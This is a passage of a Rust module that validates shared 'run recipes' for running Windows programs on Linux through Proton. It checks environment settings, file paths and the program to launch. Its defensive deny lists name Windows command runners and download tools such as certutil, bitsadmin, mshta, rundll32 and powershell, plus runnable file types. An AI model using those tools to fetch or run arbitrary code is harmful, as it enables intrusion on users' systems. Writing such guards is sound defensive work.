//! Run recipes: how a Windows program is set up and run on Linux so that it works.
//!
//! Many Windows programs run through Proton as they are. Some need more: a newer
//! build of Proton, a library of Microsoft's put in first, a library of their own
//! switched off, a setting of the program's written before it first starts. People
//! work these out one program at a time, and a run recipe is that knowledge written
//! down once so that everybody's install does it: which Proton, which pieces
//! (`winetricks` names them), which overrides and settings, and where the program
//! ends up. Like the recipes for fetching an app from its maker's website
//! (`recipe`), they are shared in a repository of their own and checked there, and a
//! person's own in `~/.config/crumpet/run-recipes/` come first.
//!
//! A run recipe says what, never how: it cannot name a command to run. What it may
//! set is listed here and checked, each kind against what it may hold, because a
//! recipe comes from someone else's hands: only the names of `winetricks` pieces,
//! only settings of Proton, Wine and the graphics layers by name, only files inside
//! the program's own Windows folder.
//!
//! It can also say which game it is in the database Lutris, Heroic and `umu-run`
//! share (Open Wine Components' umu-database): given that, Proton applies the
//! community's own fixes for the game by itself (umu-protonfixes).
//!
//! [The format was written from what Lutris's public install scripts and umu's
//! documentation show such programs to need. The recipes that come with it have
//! been checked for form, and what they lead to has been run with a stand-in for
//! `umu-run`; none has been run against a real Proton by anyone here.]

use crate::error::{Error, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::Path;

/// The form run recipes are written in. A Crumpet Market that meets a newer one leaves it out.
pub const FORMAT: u32 = 1;

/// Where the shared list is published, in the form this copy reads (see
/// `crate::published`): entries may say which versions of Crumpet Fetch they are for.
pub const SHARED: &str =
    "https://raw.githubusercontent.com/OnCrumpet/Crumpet-Fetch-Run-Recipes/published/index-v2.json";

/// The list as releases before 0.10.2 read it, read here only where the newer cannot
/// be had. (Those releases refuse a run recipe with a field they do not know, so
/// what is put in it for them carries no `fetch`.)
pub const SHARED_BEFORE: &str =
    "https://raw.githubusercontent.com/OnCrumpet/Crumpet-Fetch-Run-Recipes/published/index.json";

fn first_format() -> u32 {
    1
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct RunRecipe {
    #[serde(default = "first_format")]
    pub format: u32,
    /// The versions of Crumpet Fetch this copy of the recipe is for (`>=0.11.0`);
    /// every version where it says none. See `docs/VERSIONING.md`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fetch: Option<String>,
    /// Lower-case letters, digits and hyphens: `ubisoft-connect`.
    pub id: String,
    /// The program, as people call it.
    pub name: String,
    /// The installers this is for, by file name, whatever the capitals. A `*` stands
    /// for any run of characters: `UbisoftConnectInstaller.exe`, `Battle.net-Setup*.exe`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub installers: Vec<String>,
    /// And by where the installer is fetched from: the start of its address.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub addresses: Vec<String>,
    /// `standard` or `ge`. Left out, the person's own choice stands.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub proton: Option<String>,
    /// Which game this is in the database `umu-run` shares with Lutris and Heroic.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub umu: Option<Umu>,
    /// Pieces put into its Windows first, by the names `winetricks` knows them by.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub winetricks: Vec<String>,
    /// Libraries to take from Windows' side or Wine's, or to switch off:
    /// `"nvapi,nvapi64": "disabled"`.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub overrides: BTreeMap<String, String>,
    /// Settings of Proton, Wine and the graphics layers, by name.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub environment: BTreeMap<String, String>,
    /// What the installer is told, in place of what its kind is usually told.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installer_arguments: Option<Vec<String>>,
    /// Where the program is once installed, inside its Windows: `drive_c/Program Files/…`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub program: Option<String>,
    /// What the program is told each time it starts.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub arguments: Vec<String>,
    /// Small files of settings written into its Windows before it is installed.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<Written>,
    /// Anything the person should know, in a sentence or two.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub notes: String,
    /// Who ran it for real, with what and when. Left out for one nobody has.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tried: Option<Tried>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Umu {
    /// `umu-1174180`, `umu-starcitizen`.
    pub id: String,
    /// The store the game was bought at, as the database names it: `gog`, `egs`,
    /// `ubisoft`, `none`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub store: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Written {
    /// Inside the program's Windows. `{user}` stands for the Windows user's name.
    pub path: String,
    pub content: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Tried {
    /// `2026-11-30`.
    pub date: String,
    /// The Proton it was run on: `GE-Proton10-25`.
    pub proton: String,
    /// The system: `Arch Linux`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub system: String,
}

/// The settings a recipe may give a value: those of Proton, Wine and the graphics
/// layers, by how their names begin. Anything else would be a way to change how
/// the system itself runs things.
const SETTINGS: [&str; 9] = ["PROTON_", "DXVK_", "VKD3D_", "WINE_", "STAGING_", "SDL_", "MESA_", "RADV_", "__GL_"]; // (not shown)

/// And the ones that are the store's own to set, whatever their names begin with.
const KEPT: [&str; 6] = ["WINEPREFIX", "WINEDLLOVERRIDES", "WINESERVER", "WINELOADER", "WINEDLLPATH", "PROTONPATH"]; // (not shown)

/// Settings under those beginnings that say what to run or where to find it, not how
/// a program behaves: a command Proton starts beside the game, a library SDL loads in
/// place of its own, a folder or file to read or write. A recipe says what, never
/// how, so none of these is a recipe's to set. By how the name ends, so that one
/// added to Proton or the graphics layers tomorrow is refused too.
const NEVER: [&str; 2] = ["PROTON_REMOTE_DEBUG_CMD", "SDL_DYNAMIC_API"]; // (not shown)
const NEVER_ENDING: [&str; 9] =
    ["_CMD", "_COMMAND", "_PATH", "_DIR", "_FILE", "_LIBRARY", "_DRIVER", "_EXE", "_WRAPPER"]; // (not shown)

/// Whether a recipe may give the setting `name` a value.
fn may_set(name: &str) -> bool {
    SETTINGS.iter().any(|start| name.starts_with(start))
        && !KEPT.contains(&name)
        && !NEVER.contains(&name)
        && !NEVER_ENDING.iter().any(|end| name.ends_with(end))
}

fn valid_id(id: &str) -> bool {
    (1..=60).contains(&id.len())
        && id.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        && !id.starts_with('-')
        && !id.ends_with('-')
}

/// A path inside a program's Windows, and nowhere else.
fn inside(path: &str) -> bool {
    path.starts_with("drive_c/")
        && path.len() <= 300
        && !path.contains('\\')
        && !path.chars().any(|c| c.is_control())
        && path.split('/').all(|part| !part.is_empty() && part != "." && part != "..")
}

/// Windows' own programs that run what they are told (a command, a script, a library):
/// a recipe that named one of them as the program would be a command by another name.
const RUNS_WHAT_IT_IS_TOLD: &[&str] = &[
    "bash",        // (not shown)
    "bitsadmin",   // (not shown)
    "certutil",    // (not shown)
    "cmd",         // (not shown)
    "command",     // (not shown)
    "conhost",     // (not shown)
    "control",     // (not shown)
    "cscript",     // (not shown)
    "explorer",    // (not shown)
    "forfiles",    // (not shown)
    "hh",          // (not shown)
    "installutil", // (not shown)
    "msbuild",     // (not shown)
    "mshta",       // (not shown)
    "msiexec",     // (not shown)
    "powershell",  // (not shown)
    "pwsh",        // (not shown)
    "reg",         // (not shown)
    "regasm",      // (not shown)
    "regedit",     // (not shown)
    "regsvcs",     // (not shown)
    "regsvr32",    // (not shown)
    "rundll32",    // (not shown)
    "schtasks",    // (not shown)
    "start",       // (not shown)
    "winecmd",     // (not shown)
    "wineconsole", // (not shown)
    "winevdm",     // (not shown)
    "wmic",        // (not shown)
    "wscript",     // (not shown)
    "wsl",         // (not shown)
];

/// Endings of files that do something when they are opened, where a recipe's files are
/// settings to be read.
const RUNNABLE: &[&str] = &[
    "application", // (not shown)
    "bat",         // (not shown)
    "chm",         // (not shown)
    "cmd",         // (not shown)
    "com",         // (not shown)
    "cpl",         // (not shown)
    "dll",         // (not shown)
    "exe",         // (not shown)
    "hta",         // (not shown)
    "inf",         // (not shown)
    "jse",         // (not shown)
    "lnk",         // (not shown)
    "msc",         // (not shown)
    "msi",         // (not shown)
    "msp",         // (not shown)
    "ocx",         // (not shown)
    "pif",         // (not shown)
    "ps1",         // (not shown)
    "psd1",        // (not shown)
    "psm1",        // (not shown)
    "reg",         // (not shown)
    "scr",         // (not shown)
    "sct",         // (not shown)
    "sys",         // (not shown)
    "url",         // (not shown)
    "vbe",         // (not shown)
    "vbs",         // (not shown)
    "wsc",         // (not shown)
    "wsf",         // (not shown)
    "wsh",         // (not shown)
];

/// A part of a path as Windows reads it: whatever the capitals, and without the dots and
/// spaces it drops from the end.
fn as_windows_reads(part: &str) -> String {
    part.trim_end_matches(['.', ' ']).to_lowercase()
}

/// Is this path (`drive_c/…`) in the folder of Windows' own programs and settings?
fn of_windows(path: &str) -> bool {
    path.split('/').nth(1).is_some_and(|part| as_windows_reads(part) == "windows")
}

/// May a recipe name this file (`drive_c/…`) as the program that is started? Not one in
/// Windows' own folder, and none that runs what it is told, wherever it lies. That it is
/// also a file the program's own installer brought is seen when it is installed.
pub fn may_be_the_program(path: &str) -> bool {
    let name = as_windows_reads(path.rsplit('/').next().unwrap_or_default());
    let stem = as_windows_reads(name.strip_suffix(".exe").unwrap_or(&name));
    inside(path) && !of_windows(path) && !RUNS_WHAT_IT_IS_TOLD.contains(&stem.as_str())
}

/// Is this file (`drive_c/…`) one that Windows or somebody opening it would run, rather
/// than settings a program reads?
fn is_run(path: &str) -> bool {
    let parts: Vec<String> = path.split('/').map(as_windows_reads).collect();
    let ending = parts.last().and_then(|name| name.rsplit_once('.')).map(|(_, ending)| ending).unwrap_or_default();
    // (What lies in the Start menu's Startup folder is opened each time.)
    RUNNABLE.contains(&ending) || parts.iter().any(|part| part == "start menu" || part == "startup")
}

fn plain(text: &str, most: usize) -> bool {
    text.chars().count() <= most && !text.chars().any(|c| c.is_control())
}

impl RunRecipe {
    /// What is wrong with the recipe as written. `None` when it can be used.
    pub fn problem(&self) -> Option<String> {
        if self.format == 0 || self.format > FORMAT {
            return Some(format!(
                "it is written in form {}, and this Crumpet Market reads up to form {FORMAT}",
                self.format
            ));
        }
        if !valid_id(&self.id) {
            return Some("its id must be lower-case letters, digits and hyphens, sixty at most".into());
        }
        if self.fetch.as_deref().is_some_and(|range| crate::published::Range::parse(range).is_none()) {
            return Some("its \"fetch\" must be a range of versions such as \">=0.11.0\"".into());
        }
        if self.name.trim().is_empty() || self.name.len() > 80 {
            return Some("it needs a name of at most eighty characters".into());
        }
        if self.installers.is_empty() && self.addresses.is_empty() {
            return Some("it must say which installer it is for: \"installers\" or \"addresses\"".into());
        }
        if self.installers.len() > 12 || self.addresses.len() > 12 {
            return Some("it names more than twelve installers or addresses".into());
        }
        for name in &self.installers {
            let fine = (5..=100).contains(&name.len())
                && name.chars().all(|c| c.is_ascii_alphanumeric() || "._-+* ()".contains(c))
                && name.chars().filter(|c| c.is_ascii_alphanumeric()).count() >= 4;
            if !fine {
                return Some(format!("\"{name}\" is not an installer's file name (a * may stand for part of one)"));
            }
        }
        for address in &self.addresses {
            let host = address.strip_prefix("https://").and_then(|rest| rest.split('/').next()).unwrap_or("");
            if !host.contains('.') || address.len() > 200 || !plain(address, 200) || !address[8..].contains('/') {
                return Some(format!("\"{address}\" is not the start of an https address, host and all"));
            }
        }
        if let Some(proton) = &self.proton {
            if !matches!(proton.as_str(), "standard" | "ge") {
                return Some("\"proton\" is \"standard\" or \"ge\"".into());
            }
        }
        if let Some(umu) = &self.umu {
            let rest = umu.id.strip_prefix("umu-").unwrap_or("");
            let id = (1..=40).contains(&rest.len())
                && rest.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_' || b == b'-');
            let store = umu.store.len() <= 20 && umu.store.bytes().all(|b| b.is_ascii_lowercase());
            if !id || !store {
                return Some("\"umu\" needs an id such as umu-1174180 and a store in small letters".into());
            }
        }
        if self.winetricks.len() > 24 {
            return Some("it names more than twenty-four winetricks pieces".into());
        }
        for piece in &self.winetricks {
            let fine = (2..=40).contains(&piece.len())
                && piece.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_');
            if !fine {
                return Some(format!("\"{piece}\" is not the name of a winetricks piece"));
            }
        }
        for (libraries, how) in &self.overrides {
            let named = (1..=120).contains(&libraries.len())
                && libraries.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.,-".contains(&b));
            let known = matches!(how.as_str(), "native" | "builtin" | "native,builtin" | "builtin,native" | "disabled");
            if !named || !known {
                return Some(format!(
                    "the override of \"{libraries}\" must name libraries and say native, builtin, both in an order, or disabled"
                ));
            }
        }
        if self.environment.len() > 24 {
            return Some("it sets more than twenty-four settings".into());
        }
        for (name, value) in &self.environment {
            let shaped = name.bytes().all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
            let allowed = may_set(name);
            if !shaped || !allowed || name.len() > 60 {
                return Some(format!(
                    "\"{name}\" is not a setting of Proton, Wine or the graphics layers that a recipe may set"
                ));
            }
            if !plain(value, 200) {
                return Some(format!("the value of \"{name}\" is too long or holds something that is not text"));
            }
        }
        let told: Vec<&String> = self.installer_arguments.iter().flatten().chain(&self.arguments).collect();
        if told.len() > 16 || told.iter().any(|word| word.is_empty() || !plain(word, 200)) {
            return Some("what the installer or the program is told must be a few plain words".into());
        }
        if self.program.as_deref().is_some_and(|path| !inside(path) || !path.to_lowercase().ends_with(".exe")) {
            return Some("\"program\" must be an .exe inside its Windows: drive_c/…".into());
        }
        if self.program.as_deref().is_some_and(|path| !may_be_the_program(path)) {
            return Some("\"program\" must be the program that was installed, not one of Windows' own".into());
        }
        if self.files.len() > 8 {
            return Some("it writes more than eight files".into());
        }
        for file in &self.files {
            if !inside(&file.path.replace("{user}", "user")) {
                return Some(format!("\"{}\" is not a file inside its Windows: drive_c/…", file.path));
            }
            if of_windows(&file.path) || is_run(&file.path) {
                return Some(format!("\"{}\" is not a file of settings: a recipe writes no other kind", file.path));
            }
            if file.content.len() > 16 * 1024 || file.content.contains('\0') {
                return Some(format!("what is written to \"{}\" must be text of at most 16 KB", file.path));
            }
        }
        if !plain(&self.notes.replace('\n', " "), 600) {
            return Some("its notes are too long".into());
        }
        None
    }

    /// Is this recipe for an installer of this file name, fetched from this address?
    pub fn is_for(&self, file_name: &str, address: &str) -> bool {
        let name = file_name.to_lowercase();
        self.installers.iter().any(|pattern| matches(&pattern.to_lowercase(), &name))
            || self.addresses.iter().any(|start| address.starts_with(start.as_str()))
    }

    /// The libraries it overrides, as Wine reads them in one setting:
    /// `nvapi,nvapi64=d;d3d11=n,b`.
    pub fn overrides_setting(&self) -> String {
        self.overrides
            .iter()
            .map(|(libraries, how)| {
                let short = match how.as_str() {
                    "native" => "n",
                    "builtin" => "b",
                    "native,builtin" => "n,b",
                    "builtin,native" => "b,n",
                    _ => "d",
                };
                format!("{libraries}={short}")
            })
            .collect::<Vec<_>>()
            .join(";")
    }
}

/// Does a file name fit a pattern in which `*` stands for any run of characters?
fn matches(pattern: &str, name: &str) -> bool {
    let mut parts = pattern.split('*');
    let first = parts.next().unwrap_or("");
    let Some(mut rest) = name.strip_prefix(first) else { return false };
    let mut parts: Vec<&str> = parts.collect();
    let Some(last) = parts.pop() else { return rest.is_empty() };
    for part in parts {
        match rest.find(part) {
            Some(at) => rest = &rest[at + part.len()..],
            None => return false,
        }
    }
    rest.ends_with(last)
}

/// How many people said a recipe worked for them, and how many that it did not, on
/// one kind of system (`arch`, `debian`, `fedora`, …: see [`system_here`]).
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
pub struct Tally {
    pub system: String,
    #[serde(default)]
    pub works: u32,
    #[serde(default)]
    pub fails: u32,
}

/// What people have said of a recipe. They say it from Crumpet Market, each under their own
/// GitHub name, as a comment on the recipe's own issue in the recipes' repository
/// (see `report::Vote`); one person's latest word is the one that counts. The
/// repository counts them when it publishes the list.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
pub struct Record {
    /// The issue their words are kept on. 0 where there is none yet.
    #[serde(default)]
    pub issue: u64,
    /// When somebody last said it worked: `2026-11-30`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub last: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub votes: Vec<Tally>,
}

/// How many must have said a recipe works on a kind of system before it is used
/// there without being chosen, and how many times those who said it does not.
pub const ENOUGH: u32 = 3;

impl Record {
    /// (works, fails) on one kind of system.
    pub fn on(&self, system: &str) -> (u32, u32) {
        self.votes
            .iter()
            .filter(|tally| tally.system == system)
            .fold((0, 0), |sum, tally| (sum.0 + tally.works, sum.1 + tally.fails))
    }

    /// (works, fails) on every kind of system together.
    pub fn everywhere(&self) -> (u32, u32) {
        self.votes.iter().fold((0, 0), |sum, tally| (sum.0 + tally.works, sum.1 + tally.fails))
    }

    /// Have enough people on this kind of system said it works for it to be used
    /// there by default? Words from other systems do not count towards it: what
    /// works on one often does not on another.
    pub fn enough(&self, system: &str) -> bool {
        let (works, fails) = self.on(system);
        works >= ENOUGH && works >= fails.saturating_mul(ENOUGH)
    }
}

/// A list of run recipes as it is published or bundled.
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct Shelf {
    #[serde(default = "first_format")]
    pub format: u32,
    #[serde(default)]
    pub recipes: Vec<serde_json::Value>,
    /// What people have said of each, by its id.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub records: BTreeMap<String, Record>,
}

/// What people have said of the recipes in a list. Nothing for a list without any.
pub fn records(text: &str) -> BTreeMap<String, Record> {
    serde_json::from_str::<Shelf>(text).map(|shelf| shelf.records).unwrap_or_default()
}

/// The usable recipes in a list. One that is broken, or in a newer form than this
/// Crumpet Market reads, is left out and the rest still count. `None` when the text is no
/// such list at all.
pub fn shelf(text: &str) -> Option<Vec<RunRecipe>> {
    listed(text, crate::published::VERSION).map(|listed| listed.chosen)
}

/// A published list as a copy of `version` reads it (see [`crate::published::choose`]).
pub fn listed(text: &str, version: &str) -> Option<crate::published::Chosen<RunRecipe>> {
    let entries = crate::published::entries(text, "recipes")?;
    Some(crate::published::choose(entries, version, |entry| {
        serde_json::from_value::<RunRecipe>(entry).ok().filter(|recipe| recipe.problem().is_none())
    }))
}

/// What is wrong with a published list as a copy of `version` would read it, for
/// the checks where it is published.
pub fn list_problems(text: &str, version: &str) -> Vec<String> {
    crate::published::problems(text, "recipes", version, |entry| {
        match serde_json::from_value::<RunRecipe>(entry.clone()) {
            Err(e) => Some(format!("it is not a run recipe: {e}")), // (not shown)
            Ok(recipe) => recipe.problem(),
        }
    })
}

/// The run recipes that came with this version of Crumpet Market.
pub fn bundled() -> Vec<RunRecipe> {
    shelf(include_str!("../data/run-recipes.json")).unwrap_or_default()
}

/// The published list, with every bundled recipe it does not have added after it, so
/// that a recipe shipped in this Crumpet Market is not hidden by a list published before it.
/// A published recipe wins over a bundled one of the same id.
pub fn with_bundled(published: Vec<RunRecipe>) -> Vec<RunRecipe> {
    with_bundled_but(published, &[])
}

/// The same, leaving out the bundled copies of `left_out`: ids the list has entries
/// for, none of them for this version.
pub fn with_bundled_but(published: Vec<RunRecipe>, left_out: &[String]) -> Vec<RunRecipe> {
    let mut all = published;
    let missing: Vec<RunRecipe> = bundled()
        .into_iter()
        .filter(|one| !all.iter().any(|had| had.id == one.id) && !left_out.contains(&one.id))
        .collect();
    all.extend(missing);
    all
}

/// Read one recipe from a file's text, with what is wrong with it when something is.
pub fn read(text: &str, file_name: &str) -> std::result::Result<RunRecipe, String> {
    let recipe: RunRecipe = serde_json::from_str(text).map_err(|e| format!("it is not a run recipe: {e}"))?;
    if let Some(problem) = recipe.problem() {
        return Err(problem);
    }
    // Another copy of a recipe, for other versions, adds `@` and a word: `x@0.11.json`.
    let stem = file_name.strip_suffix(".json").unwrap_or("");
    let (named, word) = stem.split_once('@').unwrap_or((stem, "x"));
    let word_fits = !word.is_empty() && word.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-'));
    if named != recipe.id || !word_fits {
        return Err(format!("its file must be named after its id: {}.json", recipe.id));
    }
    Ok(recipe)
}

/// Read every recipe in a folder (each a `.json` file named after its id): the good
/// ones, and for each bad one its file and what is wrong.
pub fn read_folder(folder: &Path) -> (Vec<RunRecipe>, Vec<(std::path::PathBuf, String)>) {
    let mut paths: Vec<std::path::PathBuf> =
        std::fs::read_dir(folder).into_iter().flatten().flatten().map(|entry| entry.path()).collect();
    paths.retain(|path| path.extension().is_some_and(|ext| ext == "json") && path.is_file());
    paths.sort();
    let (mut good, mut bad): (Vec<RunRecipe>, Vec<_>) = (Vec::new(), Vec::new());
    for path in paths {
        let name = path.file_name().unwrap_or_default().to_string_lossy().to_string();
        let said = std::fs::read_to_string(&path).map_err(|e| e.to_string()).and_then(|text| read(&text, &name));
        match said {
            // Copies of one recipe stand side by side only for versions apart.
            Ok(recipe) if good.iter().any(|seen: &RunRecipe| seen.id == recipe.id && overlap(seen, &recipe)) => {
                bad.push((path, "another file has the same id, for some of the same versions".to_string()));
            }
            Ok(recipe) => good.push(recipe),
            Err(why) => bad.push((path, why)),
        }
    }
    (good, bad)
}

/// Are two copies of a recipe for some of the same versions? (One whose range cannot
/// be read is refused by `problem` before this is asked.)
fn overlap(one: &RunRecipe, other: &RunRecipe) -> bool {
    let range = |recipe: &RunRecipe| {
        recipe.fetch.as_deref().map_or(Some(crate::published::Range::ANY), crate::published::Range::parse)
    };
    match (range(one), range(other)) {
        (Some(a), Some(b)) => a.overlaps(&b),
        _ => true,
    }
}

/// One recipe as the text of its file.
pub fn as_text(recipe: &RunRecipe) -> String {
    serde_json::to_string_pretty(recipe).unwrap_or_default() + "\n"
}

/// Recipes as the one list that is published.
pub fn as_shelf(recipes: &[RunRecipe]) -> String {
    let shelf = Shelf {
        // In the form this copy reads; what releases before 0.10.2 read is put together
        // where the lists are published (see `docs/VERSIONING.md`).
        format: crate::published::LIST_FORMAT,
        recipes: recipes.iter().filter_map(|recipe| serde_json::to_value(recipe).ok()).collect(),
        records: BTreeMap::new(),
    };
    serde_json::to_string_pretty(&shelf).unwrap_or_default() + "\n"
}

/// A recipe that fits an installer, as it is offered to the person.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Offer {
    pub recipe: RunRecipe,
    /// From the person's own folder.
    pub own: bool,
    /// What people have said of it. None for the person's own, and for one nobody
    /// has said anything of.
    pub record: Option<Record>,
}

impl Offer {
    /// Is it the recipe of a game launcher known here (`launchers::PROGRAMS`), which this
    /// version came with too, and that has not failed on this kind of system? A game asks
    /// for its launcher by itself, so nobody has seen the launcher's page and its recipes:
    /// without the one made for it, its installer asks in English where to go, and its
    /// sign-in window can stay empty.
    pub fn is_the_launchers(&self, system: &str) -> bool {
        let id = &self.recipe.id;
        let (works, fails) = self.record.as_ref().map(|record| record.on(system)).unwrap_or_default();
        !self.own
            && crate::launchers::program(id).is_some()
            && bundled().iter().any(|recipe| recipe.id == *id)
            && (fails < ENOUGH || works > fails)
    }
}

/// Every recipe that fits an installer: the person's own first (in `own`, a
/// folder), then those of the shared list as published, or of what came with Crumpet Market
/// where that cannot be fetched. One of the person's own stands in for a shared one
/// of the same id.
pub fn offers(http: &dyn crate::http::Http, own: &Path, file_name: &str, address: &str) -> Vec<Offer> {
    offers_kept(http, own, None, file_name, address)
}

/// [`offers`], keeping in `kept` the run recipes of the shared list that last worked:
/// one the list now holds in a form this copy cannot use is taken from there, and so
/// is the whole list where it cannot be fetched (before what came with Crumpet Market).
pub fn offers_kept(
    http: &dyn crate::http::Http,
    own: &Path,
    kept: Option<&Path>,
    file_name: &str,
    address: &str,
) -> Vec<Offer> {
    let (mine, _) = read_folder(own);
    let mut found: Vec<Offer> = mine
        .into_iter()
        .filter(|recipe| recipe.is_for(file_name, address))
        .map(|recipe| Offer { recipe, own: true, record: None })
        .collect();
    // The newer list, else the one releases before 0.11 read: an empty one counts as
    // none, as a list published by mistake.
    let published = [SHARED, SHARED_BEFORE].into_iter().find_map(|at| {
        let text = crate::moved::get(http, at).ok()?;
        let read = listed(&text, crate::published::VERSION)?;
        (!read.chosen.is_empty() || !read.unreadable.is_empty()).then_some((text, read))
    });
    let last_good: Vec<RunRecipe> =
        kept.and_then(|path| std::fs::read_to_string(path).ok()).and_then(|text| shelf(&text)).unwrap_or_default();
    let (shared, mut said) = match &published {
        Some((text, read)) => {
            let used = crate::published::with_last_good(Some(read), &last_good, |one| &one.id);
            if let Some(path) = kept.filter(|_| used != last_good) {
                let _ = crate::published::keep(path, &as_shelf(&used));
            }
            (with_bundled_but(used, &read.left_out), records(text))
        }
        None if !last_good.is_empty() => (with_bundled(last_good), BTreeMap::new()),
        None => (bundled(), BTreeMap::new()),
    };
    for recipe in shared.into_iter().filter(|recipe| recipe.is_for(file_name, address)) {
        if !found.iter().any(|offer| offer.recipe.id == recipe.id) {
            let record = said.remove(&recipe.id);
            found.push(Offer { recipe, own: false, record });
        }
    }
    found
}

/// The kind of system this is, as people's words about recipes are counted by.
pub fn system_here() -> String {
    let text = std::fs::read_to_string("/etc/os-release")
        .or_else(|_| std::fs::read_to_string("/usr/lib/os-release"))
        .unwrap_or_default();
    system_of(crate::platform::parse_os_release(&text).1).to_string()
}

pub fn system_of(family: crate::platform::LinuxFamily) -> &'static str {
    use crate::platform::LinuxFamily;
    match family {
        LinuxFamily::Arch => "arch",           // (not shown)
        LinuxFamily::Debian => "debian",       // (not shown)
        LinuxFamily::Fedora => "fedora",       // (not shown)
        LinuxFamily::Suse => "suse",           // (not shown)
        LinuxFamily::Alpine => "alpine",       // (not shown)
        LinuxFamily::CrumpetOs => "crumpetos", // (not shown)
        LinuxFamily::Other => "other",         // (not shown)
    }
}

/// Which of the recipes offered is used. What the person chose, where they chose
/// (`Some("")` is their choosing none); else their own; else the one most people
/// on this kind of system say works, where enough have said so (see
/// [`Record::enough`]); else, for a game launcher known here, the recipe made for it
/// (see [`Offer::is_the_launchers`]). Any other without that weight is never used
/// unasked: it is there for the person to choose.
pub fn pick<'a>(offers: &'a [Offer], chosen: Option<&str>, system: &str) -> Option<&'a Offer> {
    match chosen {
        Some("") => return None,
        Some(id) => {
            if let Some(offer) = offers.iter().find(|offer| offer.recipe.id == id) {
                return Some(offer);
            }
            // What they chose is no longer offered: as if they had not chosen.
        }
        None => {}
    }
    if let Some(own) = offers.iter().find(|offer| offer.own) {
        return Some(own);
    }
    let lead =
        |offer: &Offer| offer.record.as_ref().map(|record| record.on(system)).map(|(w, f)| i64::from(w) - i64::from(f));
    offers
        .iter()
        .filter(|offer| offer.record.as_ref().is_some_and(|record| record.enough(system)))
        // The first of equals: `max_by_key` would take the last.
        .fold(None, |best: Option<&Offer>, offer| match best {
            Some(best) if lead(best) >= lead(offer) => Some(best),
            _ => Some(offer),
        })
        .or_else(|| offers.iter().find(|offer| offer.is_the_launchers(system)))
}

/// Where the person's choices of recipe are kept: for each program (by the name of
/// its folder, see `winrun::folder_for`) the id of a recipe, or nothing for none.
fn choices_file(config: &Path) -> std::path::PathBuf {
    config.join("run-recipe-choices.json")
}

/// What the person chose for a program: `None` when they have not, `Some("")` for
/// no recipe, else a recipe's id.
pub fn chosen(config: &Path, program: &str) -> Option<String> {
    choices(config).remove(program)
}

/// Every choice that was made. A file cut off half way (the power went as an earlier
/// version wrote it) still says what it says up to there: a program the person wanted
/// no recipe for is not given one because of that. (A choice stands on a line of its own.)
fn choices(config: &Path) -> BTreeMap<String, String> {
    let bytes = std::fs::read(choices_file(config)).unwrap_or_default();
    let text = String::from_utf8_lossy(&bytes);
    serde_json::from_str(&text).unwrap_or_else(|_| {
        let one = |line: &str| {
            serde_json::from_str::<BTreeMap<String, String>>(&format!("{{{}}}", line.trim().trim_end_matches(','))).ok()
        };
        text.lines().filter_map(one).flatten().collect()
    })
}

/// Keep the person's choice for a program (`None` to go back to having none).
pub fn choose(config: &Path, program: &str, choice: Option<&str>) -> Result<()> {
    let file = choices_file(config);
    std::fs::create_dir_all(config)?;
    // Two Crumpet programs may be told at once: neither writes over the other's.
    let _turn = crate::turn::Turn::wait(&file);
    let mut all = choices(config);
    match choice {
        Some(id) => drop(all.insert(program.to_string(), id.to_string())),
        None => drop(all.remove(program)),
    }
    crate::library::write_private(&file, serde_json::to_string_pretty(&all)?.as_bytes())
}

/// Start a run recipe from one of Lutris's install scripts, as its site gives them
/// (`https://lutris.net/api/installers/<name>`): the parts a run recipe can say are
/// taken over, and everything else is listed for whoever is writing the recipe to
/// look at. A Lutris script can run any command; a run recipe cannot, so what comes
/// out is a draft for a person to read, try and propose, never something followed
/// as it is. [Read against Lutris's scripts for Ubisoft Connect and Battle.net.]
pub fn from_lutris(answer: &str, which: usize) -> std::result::Result<(RunRecipe, Vec<String>), String> {
    let value: serde_json::Value =
        serde_json::from_str(answer).map_err(|e| format!("Lutris's answer is not JSON: {e}"))?;
    let results = value.get("results").and_then(|r| r.as_array()).ok_or("Lutris's answer lists no install scripts")?;
    let one = results.get(which).ok_or_else(|| format!("Lutris has {} scripts under that name", results.len()))?;
    let script = one.get("script").ok_or("that entry has no script")?;
    let text = |value: Option<&serde_json::Value>| value.and_then(|v| v.as_str()).unwrap_or("").to_string();
    let mut left_out: Vec<String> = Vec::new();
